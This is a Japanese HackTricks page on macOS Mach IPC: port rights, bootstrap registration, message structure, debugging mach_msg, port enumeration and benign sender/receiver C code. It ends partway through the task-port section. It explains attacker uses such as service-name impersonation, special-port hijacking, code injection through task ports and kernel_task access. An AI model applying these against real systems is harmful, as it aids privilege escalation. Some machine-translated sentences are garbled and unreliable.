# <span class="translation-source-anchor" id="macos-ipc---inter-process-communication"></span>macOS IPC - プロセス間通信

{{#include ../../../../banners/hacktricks-training.md}}

## <span class="translation-source-anchor" id="mach-messaging-via-ports"></span>ポートを介した Mach メッセージング

### <span class="translation-source-anchor" id="basic-information"></span>基本情報

Mach は、リソースを共有するための **最小単位** として **タスク** を使用し、各タスクには **複数のスレッド** を含めることができます。これらの **タスクとスレッドは、POSIX のプロセスとスレッドに 1:1 で対応します**。

タスク間の通信は、一方向の通信チャネルを利用する Mach のプロセス間通信（IPC）を介して行われます。**メッセージはポート間で転送されます**。ポートは、カーネルが管理する **メッセージキュー** のような役割を果たします。

**ポート** は Mach IPC の **基本的な** 要素です。ポートを使用して **メッセージを送信したり受信したり** できます。

各プロセスには **IPC テーブル** があり、そこには **そのプロセスの Mach ポート** が記載されています。Mach ポートの名前は、実際には数値（カーネルオブジェクトへのポインタ）です。

プロセスは、特定の権限を伴うポート名を **別のタスクに** 送ることもできます。その場合、カーネルは **送信先タスクの IPC テーブル** にそのエントリを作成します。

### <span class="translation-source-anchor" id="port-rights"></span>ポート権限

タスクが実行できる操作を定義するポート権限は、この通信において重要です。利用できる **ポート権限** は次のとおりです（[定義はこちらから](https://docs.darlinghq.org/internals/macos-specifics/mach-ports.html)):<sup>[[1]](#references)</sup>

- **受信権**。ポートに送られたメッセージを受信できます。MachポートはMPSC（複数プロデューサー、単一コンシューマー）キューです。つまり、システム全体で各ポートの**受信権は常に1つしか存在しません**（複数のプロセスが同じパイプの読み取り側のファイルディスクリプターを保持できるパイプとは異なります）。
  - **受信権を持つタスク**はメッセージを受信でき、**送信権を作成する**こともできるため、メッセージを送信できます。元々、**自身のタスクだけが自分のポー**トに対する受信権を持ちます。
  - 受信権の所有者が**終了する**か、その権利を破棄すると、**送信権は使えなくなります（dead name）。**
- **送信権**。ポートにメッセージを送信できます。
  - 送信権は**複製できる**ため、送信権を持つタスクはその権利を複製し、**第三のタスクに付与できます**。
  - **ポート権限**もMachメッセージを通じて**渡せる**ことに注意してください。
- **一度限りの送信権**。ポートにメッセージを1つ送信でき、その後は消滅します。
  - この権利は**できません**（**複製**することは）が、**移動**することはできます。
- **Port set right** は、単一のポートではなく _ポートセット_ を表します。ポートセットからメッセージをデキューすると、そのセットに含まれるいずれかのポートからメッセージがデキューされます。ポートセットを使うと、Unix における `select`/`poll`/`epoll`/`kqueue` と同様に、複数のポートを同時に監視できます。
- **デッドネーム**。これは実際のポート権ではなく、単なるプレースホルダーです。ポートが破棄されると、そのポートに対する既存のポート権はすべてデッドネームになります。

**タスクはSEND権をほかのタスクに譲渡でき**、それによって相手からメッセージを送り返せるようになります。**SEND権は複製もできるため、タスクはその権利を複製して第三のタスクに渡せます**。これと、**bootstrap server**と呼ばれる仲介プロセスを組み合わせることで、タスク間の効果的な通信が可能になります。

### <span class="translation-source-anchor" id="file-ports"></span>ファイルポート

ファイルポートを使うと、ファイルディスクリプタをMachポート内にカプセル化できます（Machポート権を使用します）。作成できるのは、 `fileport` 指定されたファイルディスクリプタから、〜を用いて `fileport_makeport` そして、そこからファイルディスクリプタを作成する `fileport` ともに `fileport_makefd`.

### <span class="translation-source-anchor" id="establishing-a-communication"></span>通信の確立

前述のとおり、Machメッセージを使って権限を送ることはできます。しかし、Machメッセージを送るための権限をすでに持っていなければ、**権限を送ることはできません**。では、最初の通信はどのように確立されるのでしょうか？

ここで関わるのが**bootstrap server**（macでは**launchd**）です。**誰でもbootstrap serverへのSEND権限を取得できる**ため、別のプロセスにメッセージを送るための権限を要求できます。

1. タスク**A**は**新しいポート**を作成し、そのポートの**RECEIVE権限**を取得します。
2. タスク**A**はRECEIVE権限の保持者として、**そのポートのSEND権限を生成します**。
3. タスク**A**は**bootstrap server**との**接続**を確立し、最初に生成したポートの**SEND権限をbootstrap serverに送ります**。
   - 誰でもbootstrap serverへのSEND権限を取得できることを思い出してください。
4. タスクAはあるものを送信します `bootstrap_register` 指定されたポートを名前に **関連付ける** ためのメッセージを、ブートストラップサーバーに送信します。たとえば `com.apple.taska`
5. タスク **B** は **bootstrap server** とやり取りし、サービス名に対する bootstrap **lookup for the service** を実行します（`bootstrap_lookup`)。そのため、bootstrap server が応答できるように、Task B は lookup メッセージの中で、以前に作成したポートへの **SEND 権**を送ります。lookup が成功すると、**server は Task A から受け取った SEND 権を複製**し、**Task B に転送します**。
   - 誰でも bootstrap server への SEND 権を取得できることを覚えておいてください。
6. この SEND 権を使って、**Task B** は **Task A に** **メッセージを** **送信**できます。
7. 双方向通信では、通常、task **B** は **RECEIVE** 権と **SEND** 権を持つ新しいポートを作成し、**SEND 権を Task A に渡します**。これにより、Task A は TASK B にメッセージを送信できます（双方向通信）。

bootstrap server は、task が申告したサービス名を **認証できません**。つまり、**task** は、たとえば **認可サービスの名前を名乗り**、すべてのリクエストを承認することで、**任意のシステム task になりすます**可能性があります。

そこで Apple は、**システムが提供するサービスの名前**を、**SIP で保護された**ディレクトリにある安全な設定ファイルに保存しています。 `/System/Library/LaunchDaemons` および `/System/Library/LaunchAgents`。各サービス名とともに、**関連付けられたバイナリも保存されます**。bootstrap serverは、これらのサービス名それぞれについて**RECEIVE権を作成し、保持します**。

これらの事前定義されたサービスでは、**lookupの処理が少し異なります**。サービス名が検索されると、launchdはそのサービスを動的に起動します。新しい処理の流れは次のとおりです。

- タスク **B** がサービス名のbootstrap **lookup** を開始します。
- **launchd** はタスクが実行中かどうかを確認し、実行中でなければ**起動します**。
- タスク **A** （サービス）が **bootstrap check-in** を実行します（`bootstrap_check_in()`)。ここでは、**bootstrap** サーバーが SEND 権を作成して保持し、**RECEIVE 権を Task A に移譲します**。
- launchd は **SEND 権を複製して Task B に送ります**。
- Task **B** は、**RECEIVE** 権と **SEND** 権を持つ新しいポートを生成し、**SEND 権を Task A に渡します**。これにより、Task A（svc）は TASK B にメッセージを送信できます（双方向通信）。

ただし、このプロセスが適用されるのは、事前定義されたシステムタスクだけです。システムタスク以外は引き続き当初の説明どおりに動作するため、なりすましが可能になるおそれがあります。

> [!CAUTION]
> したがって、launchd がクラッシュするとシステム全体がクラッシュするため、launchd をクラッシュさせてはいけません。

### <span class="translation-source-anchor" id="a-mach-message"></span>Mach メッセージ

[詳細はこちら](https://sector7.computest.nl/post/2023-10-xpc-audit-token-spoofing/)<sup>[[4]](#references)</sup>

その `mach_msg` この関数は、実質的にシステムコールであり、Machメッセージの送受信に使用されます。この関数では、送信するメッセージを最初の引数として渡す必要があります。このメッセージは、次のもので始まる必要があります。 `mach_msg_header_t` 構造で、その後に実際のメッセージ内容が続きます。構造は次のように定義されます：

```c
typedef struct {
	mach_msg_bits_t               msgh_bits;
	mach_msg_size_t               msgh_size;
	mach_port_t                   msgh_remote_port;
	mach_port_t                   msgh_local_port;
	mach_port_name_t              msgh_voucher_port;
	mach_msg_id_t                 msgh_id;
} mach_msg_header_t;
```

_**受信権**_ を持つプロセスは、Mach port でメッセージを受信できます。逆に、**送信側**には _**送信権**_ または _**一度限りの送信権**_ が付与されます。一度限りの送信権は1件のメッセージの送信にしか使用できず、その後は無効になります。<sup>[[11]](#references)</sup>

最初のフィールド **`msgh_bits`** はビットマップです。

- 最初のビット（最上位ビット）は、メッセージが複合型であることを示すために使用されます（詳細は後述します）
- 3番目と4番目のビットはカーネルによって使用されます
- **2バイト目の下位5ビット**は、キーと値の組み合わせを送信するための別の種類のポートである**voucher**に使用できます
- **3バイト目の下位5ビット**は、**ローカルポート**に使用できます
- **4バイト目の下位5ビット**は、**リモートポート**に使用できます

voucher、ローカルポート、リモートポートに指定できる型は次のとおりです（[**mach/message.h**](https://opensource.apple.com/source/xnu/xnu-7195.81.3/osfmk/mach/message.h.auto.html)より）。<sup>[[5]](#references)</sup>

```c
#define MACH_MSG_TYPE_MOVE_RECEIVE      16      /* Must hold receive right */
#define MACH_MSG_TYPE_MOVE_SEND         17      /* Must hold send right(s) */
#define MACH_MSG_TYPE_MOVE_SEND_ONCE    18      /* Must hold sendonce right */
#define MACH_MSG_TYPE_COPY_SEND         19      /* Must hold send right(s) */
#define MACH_MSG_TYPE_MAKE_SEND         20      /* Must hold receive right */
#define MACH_MSG_TYPE_MAKE_SEND_ONCE    21      /* Must hold receive right */
#define MACH_MSG_TYPE_COPY_RECEIVE      22      /* NOT VALID */
#define MACH_MSG_TYPE_DISPOSE_RECEIVE   24      /* must hold receive right */
#define MACH_MSG_TYPE_DISPOSE_SEND      25      /* must hold send right(s) */
#define MACH_MSG_TYPE_DISPOSE_SEND_ONCE 26      /* must hold sendonce right */
```

たとえば、`MACH_MSG_TYPE_MAKE_SEND_ONCE` は、このポートに対して **send-once** **right** を派生させて転送する必要があることを **示す** ために使用できます。また、受信者が返信できないようにするため、`MACH_PORT_NULL` と指定することもできます。

簡単に **双方向通信** を実現するため、プロセスは Mach **メッセージヘッダー** に _返信ポート_ と呼ばれる **Mach ポート**（**`msgh_local_port`**）を指定できます。メッセージの **受信者** は、このポートに **返信を送信** できます。

> [!TIP]
> この種の双方向通信は、応答を期待する XPC メッセージで使用されます（`xpc_connection_send_message_with_reply` と `xpc_connection_send_message_with_reply_sync`）。ただし、前述のとおり、双方向通信を実現するには **通常、別々のポートが作成されます**。

メッセージヘッダーのその他のフィールドは次のとおりです。

- `msgh_size`: パケット全体のサイズ。
- `msgh_remote_port`: このメッセージが送信されるポート。
- `msgh_voucher_port`: [Mach voucher](https://robert.sesek.com/2023/6/mach_vouchers.html)。
- `msgh_id`: このメッセージの ID。受信者が解釈します。

> [!CAUTION]
> **Mach メッセージは `mach port` を介して送信されます**。これは Mach カーネルに組み込まれた、**受信者が1つ**、**送信者が複数** の通信チャネルです。**複数のプロセス** が Mach ポートに **メッセージを送信** できますが、ある時点でそこから **読み取れるのは1つのプロセスだけ** です。

メッセージは **`mach_msg_header_t`** ヘッダー、その後に続く **本文**、さらに存在する場合は **トレーラー** で構成され、メッセージへの返信を許可できます。この場合、カーネルは一方のタスクからもう一方のタスクへメッセージを渡すだけで済みます。

**トレーラー** は **カーネルによってメッセージに追加される情報** であり、ユーザーは設定できません。メッセージ受信時にフラグ `MACH_RCV_TRAILER_<trailer_opt>` を使用して要求できます（要求できる情報には複数の種類があります）。

#### <span class="translation-source-anchor" id="complex-messages"></span>複雑なメッセージ

ただし、追加のポート権限を渡したりメモリを共有したりするものなど、より **複雑な** メッセージもあります。この場合、カーネルはそれらのオブジェクトも受信者に送る必要があります。このような場合、ヘッダーの `msgh_bits` の最上位ビットがセットされます。

渡すことができるディスクリプターは、[**`mach/message.h`**](https://opensource.apple.com/source/xnu/xnu-7195.81.3/osfmk/mach/message.h.auto.html) で定義されています：<sup>[[5]](#references)</sup>

```c
#define MACH_MSG_PORT_DESCRIPTOR                0
#define MACH_MSG_OOL_DESCRIPTOR                 1
#define MACH_MSG_OOL_PORTS_DESCRIPTOR           2
#define MACH_MSG_OOL_VOLATILE_DESCRIPTOR        3
#define MACH_MSG_GUARDED_PORT_DESCRIPTOR        4

#pragma pack(push, 4)

typedef struct{
	natural_t                     pad1;
	mach_msg_size_t               pad2;
	unsigned int                  pad3 : 24;
	mach_msg_descriptor_type_t    type : 8;
} mach_msg_type_descriptor_t;
```

32ビットでは、すべてのディスクリプタは12Bで、ディスクリプタの種類は11バイト目にあります。64ビットでは、サイズはさまざまです。

> [!CAUTION]
> カーネルはディスクリプタを一方のタスクからもう一方のタスクへコピーしますが、その前に **カーネルメモリ内にコピーを作成します**。「Feng Shui」として知られるこの手法は、プロセスに自分自身宛てのディスクリプタを送信させ、**カーネルに自身のメモリ内でデータをコピーさせる**ために、複数のエクスプロイトで悪用されてきました。その後、プロセスはメッセージを受信できます（カーネルはそれらを解放します）。
>
> **脆弱なプロセスにポート権限を送信する**ことも可能で、そのプロセスが権限を処理していなくても、ポート権限はプロセス内に現れます。

### <span class="translation-source-anchor" id="mac-ports-apis"></span>Mac Ports API

ポートはタスクの名前空間に紐づいているため、ポートを作成または検索する際には、タスクの名前空間も照会されます（詳しくは `mach/mach_port.h` を参照）:<sup>[[6]](#references)</sup>

- **`mach_port_allocate` | `mach_port_construct`**: ポートを **作成** します。
  - `mach_port_allocate` は **ポートセット** も作成できます。これはポートのグループに対する受信権です。メッセージを受信すると、そのメッセージがどのポートから来たかが示されます。
- `mach_port_allocate_name`: ポートの名前を変更します（デフォルトでは32ビット整数）
- `mach_port_names`: 対象からポート名を取得します
- `mach_port_type`: ある名前に対してタスクが持つ権限を取得します
- `mach_port_rename`: ポートの名前を変更します（FDに対するdup2と同様）
- `mach_port_allocate`: 新しいRECEIVE、PORT_SET、またはDEAD_NAMEを割り当てます
- `mach_port_insert_right`: RECEIVEを持つポートで新しい権限を作成します
- `mach_port_...`
- **`mach_msg`** | **`mach_msg_overwrite`**: **Machメッセージの送受信** に使用する関数です。overwrite版では、メッセージ受信用に別のバッファを指定できます（もう一方の版では同じバッファを再利用します）。

### <span class="translation-source-anchor" id="debug-mach_msg"></span>mach_msgのデバッグ

関数 **`mach_msg`** と **`mach_msg_overwrite`** はメッセージの送受信に使用されるため、これらにブレークポイントを設定すると、送受信されるメッセージを調べられます。

たとえば、デバッグ可能なアプリケーションを起動してデバッグを始めてください。そのアプリケーションは **この関数を使用する`libSystem.B`をロードします**。

<pre class="language-armasm"><code class="lang-armasm"><strong>(lldb) b mach_msg
</strong>Breakpoint 1: where = libsystem_kernel.dylib`mach_msg, address = 0x00000001803f6c20
<strong>(lldb) r
</strong>Process 71019 launched: '/Users/carlospolop/Desktop/sandboxedapp/SandboxedShellAppDown.app/Contents/MacOS/SandboxedShellApp' (arm64)
Process 71019 stopped
* thread #1, queue = 'com.apple.main-thread', stop reason = breakpoint 1.1
    frame #0: 0x0000000181d3ac20 libsystem_kernel.dylib`mach_msg
libsystem_kernel.dylib`mach_msg:
->  0x181d3ac20 <+0>:  pacibsp
    0x181d3ac24 <+4>:  sub    sp, sp, #0x20
    0x181d3ac28 <+8>:  stp    x29, x30, [sp, #0x10]
    0x181d3ac2c <+12>: add    x29, sp, #0x10
Target 0: (SandboxedShellApp) stopped.
<strong>(lldb) bt
</strong>* thread #1, queue = 'com.apple.main-thread', stop reason = breakpoint 1.1
  * frame #0: 0x0000000181d3ac20 libsystem_kernel.dylib`mach_msg
    frame #1: 0x0000000181ac3454 libxpc.dylib`_xpc_pipe_mach_msg + 56
    frame #2: 0x0000000181ac2c8c libxpc.dylib`_xpc_pipe_routine + 388
    frame #3: 0x0000000181a9a710 libxpc.dylib`_xpc_interface_routine + 208
    frame #4: 0x0000000181abbe24 libxpc.dylib`_xpc_init_pid_domain + 348
    frame #5: 0x0000000181abb398 libxpc.dylib`_xpc_uncork_pid_domain_locked + 76
    frame #6: 0x0000000181abbbfc libxpc.dylib`_xpc_early_init + 92
    frame #7: 0x0000000181a9583c libxpc.dylib`_libxpc_initializer + 1104
    frame #8: 0x000000018e59e6ac libSystem.B.dylib`libSystem_initializer + 236
    frame #9: 0x0000000181a1d5c8 dyld`invocation function for block in dyld4::Loader::findAndRunAllInitializers(dyld4::RuntimeState&) const::$_0::operator()() const + 168
</code></pre>

**`mach_msg`** の引数を取得するには、レジスタを確認します。これらが引数です（[mach/message.h](https://opensource.apple.com/source/xnu/xnu-7195.81.3/osfmk/mach/message.h.auto.html) から）:

```c
__WATCHOS_PROHIBITED __TVOS_PROHIBITED
extern mach_msg_return_t        mach_msg(
	mach_msg_header_t *msg,
	mach_msg_option_t option,
	mach_msg_size_t send_size,
	mach_msg_size_t rcv_size,
	mach_port_name_t rcv_name,
	mach_msg_timeout_t timeout,
	mach_port_name_t notify);
```

レジストリから値を取得します。

```armasm
reg read $x0 $x1 $x2 $x3 $x4 $x5 $x6
      x0 = 0x0000000124e04ce8 ;mach_msg_header_t (*msg)
      x1 = 0x0000000003114207 ;mach_msg_option_t (option)
      x2 = 0x0000000000000388 ;mach_msg_size_t (send_size)
      x3 = 0x0000000000000388 ;mach_msg_size_t (rcv_size)
      x4 = 0x0000000000001f03 ;mach_port_name_t (rcv_name)
      x5 = 0x0000000000000000 ;mach_msg_timeout_t (timeout)
      x6 = 0x0000000000000000 ;mach_port_name_t (notify)
```

最初の引数を確認してメッセージヘッダーを調べます：

```armasm
(lldb) x/6w $x0
0x124e04ce8: 0x00131513 0x00000388 0x00000807 0x00001f03
0x124e04cf8: 0x00000b07 0x40000322

; 0x00131513 -> mach_msg_bits_t (msgh_bits) = 0x13 (MACH_MSG_TYPE_COPY_SEND) in local | 0x1500 (MACH_MSG_TYPE_MAKE_SEND_ONCE) in remote | 0x130000 (MACH_MSG_TYPE_COPY_SEND) in voucher
; 0x00000388 -> mach_msg_size_t (msgh_size)
; 0x00000807 -> mach_port_t (msgh_remote_port)
; 0x00001f03 -> mach_port_t (msgh_local_port)
; 0x00000b07 -> mach_port_name_t (msgh_voucher_port)
; 0x40000322 -> mach_msg_id_t (msgh_id)
```

その種の `mach_msg_bits_t` は、返信を可能にするためによく使われます。

### <span class="translation-source-anchor" id="enumerate-ports"></span>ポートの列挙

```bash
lsmp -p <pid>

sudo lsmp -p 1
Process (1) : launchd
  name      ipc-object    rights     flags   boost  reqs  recv  send sonce oref  qlimit  msgcount  context            identifier  type
---------   ----------  ----------  -------- -----  ---- ----- ----- ----- ----  ------  --------  ------------------ ----------- ------------
0x00000203  0x181c4e1d  send        --------        ---            2                                                  0x00000000  TASK-CONTROL SELF (1) launchd
0x00000303  0x183f1f8d  recv        --------     0  ---      1               N        5         0  0x0000000000000000
0x00000403  0x183eb9dd  recv        --------     0  ---      1               N        5         0  0x0000000000000000
0x0000051b  0x1840cf3d  send        --------        ---            2        ->        6         0  0x0000000000000000 0x00011817  (380) WindowServer
0x00000603  0x183f698d  recv        --------     0  ---      1               N        5         0  0x0000000000000000
0x0000070b  0x175915fd  recv,send   ---GS---     0  ---      1     2         Y        5         0  0x0000000000000000
0x00000803  0x1758794d  send        --------        ---            1                                                  0x00000000  CLOCK
0x0000091b  0x192c71fd  send        --------        D--            1        ->        1         0  0x0000000000000000 0x00028da7  (418) runningboardd
0x00000a6b  0x1d4a18cd  send        --------        ---            2        ->       16         0  0x0000000000000000 0x00006a03  (92247) Dock
0x00000b03  0x175a5d4d  send        --------        ---            2        ->       16         0  0x0000000000000000 0x00001803  (310) logd
[...]
0x000016a7  0x192c743d  recv,send   --TGSI--     0  ---      1     1         Y       16         0  0x0000000000000000
                  +     send        --------        ---            1         <-                                       0x00002d03  (81948) seserviced
                  +     send        --------        ---            1         <-                                       0x00002603  (74295) passd
                  [...]
```

**name** はポートに付けられるデフォルトの名前です（最初の3バイトで値が **増加** していることを確認してください）。**`ipc-object`** は、ポート固有の **識別子** を **難読化** したものです。\
また、**`send`** 権限しかないポートは、その **所有者を識別** していることにも注目してください（ポート名 + pid）。\
さらに、**`+`** は **同じポートに接続している他のタスク** を示すために使われています。

[**procesxp**](https://www.newosxbook.com/tools/procexp.html) を使って、**登録済みのサービス名** も確認できます（`com.apple.system-task-port` が必要なため、SIPを無効にしておく必要があります）。

```
procesp 1 ports
```

このツールは、iOSで[http://newosxbook.com/tools/binpack64-256.tar.gz](http://newosxbook.com/tools/binpack64-256.tar.gz)からダウンロードしてインストールできます。

### <span class="translation-source-anchor" id="code-example"></span>コード例

**送信側** がポートを **割り当て**、名前 `org.darlinghq.example` に対する **送信権** を作成して **bootstrap server** に送る一方、送信側はその名前に対する **送信権** を要求し、それを使って **メッセージを送信** している点に注目してください。<sup>[[1]](#references)</sup>

{{#tabs}}
{{#tab name="receiver.c"}}

```c
// Code from https://docs.darlinghq.org/internals/macos-specifics/mach-ports.html
// gcc receiver.c -o receiver

#include <stdio.h>
#include <mach/mach.h>
#include <servers/bootstrap.h>

int main() {

    // Create a new port.
    mach_port_t port;
    kern_return_t kr = mach_port_allocate(mach_task_self(), MACH_PORT_RIGHT_RECEIVE, &port);
    if (kr != KERN_SUCCESS) {
        printf("mach_port_allocate() failed with code 0x%x\n", kr);
        return 1;
    }
    printf("mach_port_allocate() created port right name %d\n", port);


    // Give us a send right to this port, in addition to the receive right.
    kr = mach_port_insert_right(mach_task_self(), port, port, MACH_MSG_TYPE_MAKE_SEND);
    if (kr != KERN_SUCCESS) {
        printf("mach_port_insert_right() failed with code 0x%x\n", kr);
        return 1;
    }
    printf("mach_port_insert_right() inserted a send right\n");


    // Send the send right to the bootstrap server, so that it can be looked up by other processes.
    kr = bootstrap_register(bootstrap_port, "org.darlinghq.example", port);
    if (kr != KERN_SUCCESS) {
        printf("bootstrap_register() failed with code 0x%x\n", kr);
        return 1;
    }
    printf("bootstrap_register()'ed our port\n");


    // Wait for a message.
    struct {
        mach_msg_header_t header;
        char some_text[10];
        int some_number;
        mach_msg_trailer_t trailer;
    } message;

    kr = mach_msg(
        &message.header,  // Same as (mach_msg_header_t *) &message.
        MACH_RCV_MSG,     // Options. We're receiving a message.
        0,                // Size of the message being sent, if sending.
        sizeof(message),  // Size of the buffer for receiving.
        port,             // The port to receive a message on.
        MACH_MSG_TIMEOUT_NONE,
        MACH_PORT_NULL    // Port for the kernel to send notifications about this message to.
    );
    if (kr != KERN_SUCCESS) {
        printf("mach_msg() failed with code 0x%x\n", kr);
        return 1;
    }
    printf("Got a message\n");

    message.some_text[9] = 0;
    printf("Text: %s, number: %d\n", message.some_text, message.some_number);
}
```

{{#endtab}}

{{#tab name="sender.c"}}

```c
// Code from https://docs.darlinghq.org/internals/macos-specifics/mach-ports.html
// gcc sender.c -o sender

#include <stdio.h>
#include <mach/mach.h>
#include <servers/bootstrap.h>

int main() {

    // Lookup the receiver port using the bootstrap server.
    mach_port_t port;
    kern_return_t kr = bootstrap_look_up(bootstrap_port, "org.darlinghq.example", &port);
    if (kr != KERN_SUCCESS) {
        printf("bootstrap_look_up() failed with code 0x%x\n", kr);
        return 1;
    }
    printf("bootstrap_look_up() returned port right name %d\n", port);


    // Construct our message.
    struct {
        mach_msg_header_t header;
        char some_text[10];
        int some_number;
    } message;

    message.header.msgh_bits = MACH_MSGH_BITS(MACH_MSG_TYPE_COPY_SEND, 0);
    message.header.msgh_remote_port = port;
    message.header.msgh_local_port = MACH_PORT_NULL;

    strncpy(message.some_text, "Hello", sizeof(message.some_text));
    message.some_number = 35;

    // Send the message.
    kr = mach_msg(
        &message.header,  // Same as (mach_msg_header_t *) &message.
        MACH_SEND_MSG,    // Options. We're sending a message.
        sizeof(message),  // Size of the message being sent.
        0,                // Size of the buffer for receiving.
        MACH_PORT_NULL,   // A port to receive a message on, if receiving.
        MACH_MSG_TIMEOUT_NONE,
        MACH_PORT_NULL    // Port for the kernel to send notifications about this message to.
    );
    if (kr != KERN_SUCCESS) {
        printf("mach_msg() failed with code 0x%x\n", kr);
        return 1;
    }
    printf("Sent a message\n");
}
```

{{#endtab}}
{{#endtabs}}

## <span class="translation-source-anchor" id="privileged-ports"></span>特権ポート

一部の特別なポートでは、そのポートに対する **SEND** 権限を持つタスクが、**特定の機密性の高い操作を実行したり、特定の機密性の高いデータにアクセスしたり** できます。これらのポートは、その機能に加え、**タスク間で SEND 権限を共有できる** ことから、攻撃者にとって興味深いものです。

### <span class="translation-source-anchor" id="host-特殊ポート"></span><span class="translation-source-anchor" id="host-special-ports"></span>ホスト特殊ポート

これらのポートは番号で表されます。

**SEND** 権限は **`host_get_special_port`** を呼び出すことで、**RECEIVE** 権限は **`host_set_special_port`** を呼び出すことで取得できます。ただし、どちらの呼び出しにも、root のみがアクセスできる **`host_priv`** ポートが必要です。さらに、以前は root が **`host_set_special_port`** を呼び出して任意のポートを乗っ取ることができ、たとえば `HOST_KEXTD_PORT` を乗っ取ってコード署名をバイパスできました（現在は SIP によって防止されています）。

これらは2つのグループに分かれます。**最初の7つのポートはカーネルが所有**しており、1番は`HOST_PORT`、2番は`HOST_PRIV_PORT`、3番は`HOST_IO_MASTER_PORT`、7番は`HOST_MAX_SPECIAL_KERNEL_PORT`です。\
番号**8** **から**始まるポートは**システムデーモンが所有**しており、その宣言は[**`host_special_ports.h`**](https://opensource.apple.com/source/xnu/xnu-4570.1.46/osfmk/mach/host_special_ports.h.auto.html)にあります。

- **ホストポート**: プロセスがこのポートに対する **SEND** 権限を持つ場合、以下のようなルーチンを呼び出して **システム** に関する **情報** を取得できます。
  - `host_processor_info`: プロセッサ情報を取得
  - `host_info`: ホスト情報を取得
  - `host_virtual_physical_table_info`: 仮想／物理ページテーブル（MACH_VMDEBUG が必要）
  - `host_statistics`: ホスト統計情報を取得
  - `mach_memory_info`: カーネルメモリのレイアウトを取得
- **ホスト特権ポート**: このポートに対する **SEND** 権限を持つプロセスは、起動データの表示やカーネル拡張の読み込みの試行など、**特権的な操作** を実行できます。この権限を取得するには、**プロセスが root である必要があります**。
  - さらに、**`kext_request`** API を呼び出すには、Apple のバイナリにのみ付与される別のエンタイトルメント **`com.apple.private.kext*`** が必要です。
  - 呼び出し可能なその他のルーチンは以下のとおりです。
    - `host_get_boot_info`: `machine_boot_info()` を取得
    - `host_priv_statistics`: 特権統計情報を取得
    - `vm_allocate_cpm`: 連続した物理メモリを割り当て
    - `host_processors`: ホストプロセッサへの送信権限
    - `mach_vm_wire`: メモリを常駐させる
  - **root** はこの権限にアクセスできるため、`host_set_[special/exception]_port[s]` を呼び出して **ホスト特殊ポートまたは例外ポートを乗っ取る** ことができます。

以下を実行すると、**すべてのホスト特殊ポートを確認** できます。

```bash
procexp all ports | grep "HSP"
```

### <span class="translation-source-anchor" id="task-special-ports"></span>タスクの特別なポート

これらはよく知られたサービス用に予約されたポートです。`task_[get/set]_special_port` を呼び出すことで取得・設定できます。これらは `task_special_ports.h` にあります。

```c
typedef	int	task_special_port_t;

#define TASK_KERNEL_PORT	1	/* Represents task to the outside
					   world.*/
#define TASK_HOST_PORT		2	/* The host (priv) port for task.  */
#define TASK_BOOTSTRAP_PORT	4	/* Bootstrap environment for task. */
#define TASK_WIRED_LEDGER_PORT	5	/* Wired resource ledger for task. */
#define TASK_PAGED_LEDGER_PORT	6	/* Paged resource ledger for task. */
```

ここから [here](https://web.mit.edu/darwin/src/modules/xnu/osfmk/man/task_get_special_port.html):<sup>[[8]](#references)</sup>

- **TASK_KERNEL_PORT**\[task-self send right]: このタスクを制御するために使用されるポート。タスクに影響するメッセージの送信に使用されます。これは **mach_task_self（下記の「タスクポート」を参照）** が返すポートです。
- **TASK_BOOTSTRAP_PORT**\[bootstrap send right]: タスクのブートストラップポート。他のシステムサービスのポートを返すよう要求するメッセージの送信に使用されます。
- **TASK_HOST_NAME_PORT**\[host-self send right]: このタスクが属するホストの情報を要求するために使用されるポート。これは **mach_host_self** が返すポートです。
- **TASK_WIRED_LEDGER_PORT**\[ledger send right]: このタスクが有線カーネルメモリを取得する元を示すポート。
- **TASK_PAGED_LEDGER_PORT**\[ledger send right]: このタスクがデフォルトのメモリ管理下にあるメモリを取得する元を示すポート。

### <span class="translation-source-anchor" id="task-ports"></span>タスクポート

もともと Mach には「プロセス」はなく、「タスク」がありました。タスクはスレッドのコンテナに近いものと考えられていました。Mach が BSD と統合された際、**各タスクは BSD プロセスに対応付けられました**。そのため、すべての BSD プロセスはプロセスとして必要な情報を持ち、すべての Mach タスクも内部の仕組みを持っています（存在しない pid 0 は例外で、これはその `kernel_task`).

これに関連する非常に興味深い関数が2つあります。<sup>[[7]](#references)</sup>

- `task_for_pid(target_task_port, pid, &task_port_of_pid)`: によって指定されたものに関連するタスクの task por に対する SEND 権を取得する `pid` そして、指定された先に渡してください `target_task_port` （通常は、これを使用した呼び出し元のタスクです `mach_task_self()`, ただし、別のタスクを介した SEND ポートである可能性もあります。)
- `pid_for_task(task, &pid)`: タスクへの SEND 権限が与えられた場合、そのタスクがどの PID に関連付けられているかを特定する。

タスク内で操作を実行するには、そのタスクには a が必要だった `SEND` 自身を呼び出す権利 `mach_task_self()` （それが使用するその `task_self_trap` (28)). この権限があれば、タスクは次のような複数の操作を実行できます。

- `task_threads`: タスクの各スレッドのすべてのタスクポートに対するSEND権を取得する
- `task_info`: タスクに関する情報を取得
- `task_suspend/resume`: タスクを一時停止または再開する
- `task_[get/set]_special_port`
- `thread_create`: スレッドを作成
- `task_[get/set]_state`: タスクの状態を制御する
- その他の情報は [**mach/task.h**](https://github.com/phracker/MacOSX-SDKs/blob/master/MacOSX11.3.sdk/System/Library/Frameworks/Kernel.framework/Versions/A/Headers/mach/task.h)

> [!CAUTION]
> **別のタスク**の task port に対する SEND 権限があれば、その別のタスクに対してもこのような操作を実行できることに注意してください。

さらに、task port も **`vm_map`** ポートであり、これにより呼び出し元は、次のような関数を使ってタスク内のメモリを **読み取り、操作** できます `vm_read()` および `vm_write()`. これは、別のタスクのタスクポートに対する SEND 権限を持つタスクは、**そのタスクにコードを注入できる**ことを意味します。

**カーネルもタスクである**ため、誰かが**SEND 権限**を取得できた場合、**`kernel_task`**、カーネルに任意の処理を実行させられるようになります（ジェイルブレイク）。

- 呼び出し `mach_task_self()` 呼び出し元タスクがこのポートの**名前を取得する**ためです。このポートが**継承**されるのは、**`exec()`**; 新しいタスクが作成され、 `fork()` 新しいタスクポートを取得する（特例として、タスクも、...の後に新しいタスクポートを取得する `exec()`suid バイナリ内で）。タスクを起動してそのポートを取得する唯一の方法は、["port swap dance"を行うことです](https://robert.sesek.com/2014/1/changes_to_xnu_mach_ipc.html) あることをしている間に `fork()`.
- これらはポートにアクセスするための制限です（取得元は `macos_task_policy` バイナリから `AppleMobileFileIntegrity`):
  - アプリに **`com.apple.security.get-task-allow` entitlement** を持つプロセスは、**同じユーザーであればタスクポートにアクセスできます**（デバッグのために Xcode が追加することがよくあります）。**公証**プロセスでは、製品版リリースでこれを許可しません。
